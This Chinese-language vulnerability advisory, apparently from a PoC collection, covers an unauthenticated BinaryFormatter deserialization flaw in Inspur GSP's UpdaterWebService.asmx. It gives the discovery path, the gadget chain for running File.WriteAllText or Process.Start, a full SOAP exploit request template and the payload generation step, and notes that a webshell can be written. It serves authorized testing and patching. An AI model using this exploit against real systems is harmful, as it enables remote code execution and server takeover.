---
title: 浪潮GSP企业管理软件 GSPUpdaterWebService.asmx 反序列化漏洞（GetDownloadItemsByUnitIDs）
cve: ''
severity: 严重
type: 反序列化漏洞
vendor: 浪潮
product: 浪潮GSP企业管理软件
published: '2026-12-09'
poc: Public
language: http
source: 某新能源企业 ERP（授权测试补录）
references:
  - https://haiyue.inspur.com/ecloud/cslm/cpaqgg/2025070216284457722/index.html
  - https://haiyue.inspur.com/ecloud/cslm/cpaqgg/2025070409352549113/index.html
biupoc_url: ''
---

# 浪潮GSP企业管理软件 GSPUpdaterWebService.asmx 反序列化漏洞

> 来源：本机授权渗透测试补录（2026-12-09），与厂商 INSPUR-GS 系列反序列化公告同类。
> 仅用于安全研究与授权测试。

## 概要

- **危害等级**：严重
- **漏洞类型**：反序列化漏洞（BinaryFormatter）
- **影响产品**：浪潮 GSP/GS 企业管理软件（GSPUpdaterWebService）
- **接口**：`/cwbase/gsp/webservice/GSPUpdaterWebService/UpdaterWebService.asmx`
- **操作**：`GetDownloadItemsByUnitIDs`
- **认证**：不需要

## 发现路径（可复现）

该服务路径并非目录爆破得到，而是来自**公开的 GSP 客户端配置**：

```text
GET /cwbase/smartclient/GSPUniversalConfiguration.zip   （无需登录）
  └─ gspuniversalconfiguration.config
       <add PropertyName="sys.webServiceDir" Value="/cwbase/GSP/webservice" />
       <add ItemCode="02" Value="GSP/webservice/GSPUpdaterWebService/UpdaterWebService.asmx" />
```

拿到配置后逐条访问 `?WSDL` 即可枚举服务与操作。

## 漏洞描述

`GetDownloadItemsByUnitIDs` 的 `downloadUnitExtends` 参数经 Base64 解码后直接交给
`Genersoft.Platform.Core.Common.Serializer.Deserialize` → `BinaryFormatter.Deserialize`，
无类型白名单。构造 `SortedSet<string> + ComparisonComparer + DelegateSerializationHolder`
gadget，可把任意两参数静态方法（如 `File.WriteAllText`、`Process.Start`）作为比较委托执行。
反序列化在业务校验之前发生，因此即使接口随后返回“数组为空”错误，副作用（写文件/起进程）已经完成。

## PoC

```http
POST /cwbase/gsp/webservice/GSPUpdaterWebService/UpdaterWebService.asmx HTTP/1.1
Host: {{Hostname}}
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/GetDownloadItemsByUnitIDs"

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetDownloadItemsByUnitIDs xmlns="http://tempuri.org/">
      <downloadUnitExtends>{{base64_binaryformatter_payload}}</downloadUnitExtends>
    </GetDownloadItemsByUnitIDs>
  </soap:Body>
</soap:Envelope>
```

payload 生成（Linux/mono）：`gen_write.exe <目标路径> <内容文件> <输出.bin>`，将 `.bin` 做 Base64 填入
`downloadUnitExtends`。

## 验证要点

- 合法 Base64 但非序列化数据 → `SerializationException: 在分析完成之前就遇到流结尾`（证明反序列化可达）；
- 构造的 gadget → 返回 HTTP 500，SOAP Fault 常见“输入的下载单元标识数组为空引用或项数为零！”，
  但副作用已执行（可写 WebShell/起进程）；
- `?WSDL` 应包含 `GetDownloadItemsByUnitIDs`、`GetDownloadItemByID`、`GetUnitInfosByDownloadItems`。

## 修复建议

升级到含 INSPUR-GS 反序列化补丁的版本；对 `downloadUnitExtends` 使用白名单序列化器/类型校验；
限制该 WebService 的对外暴露。
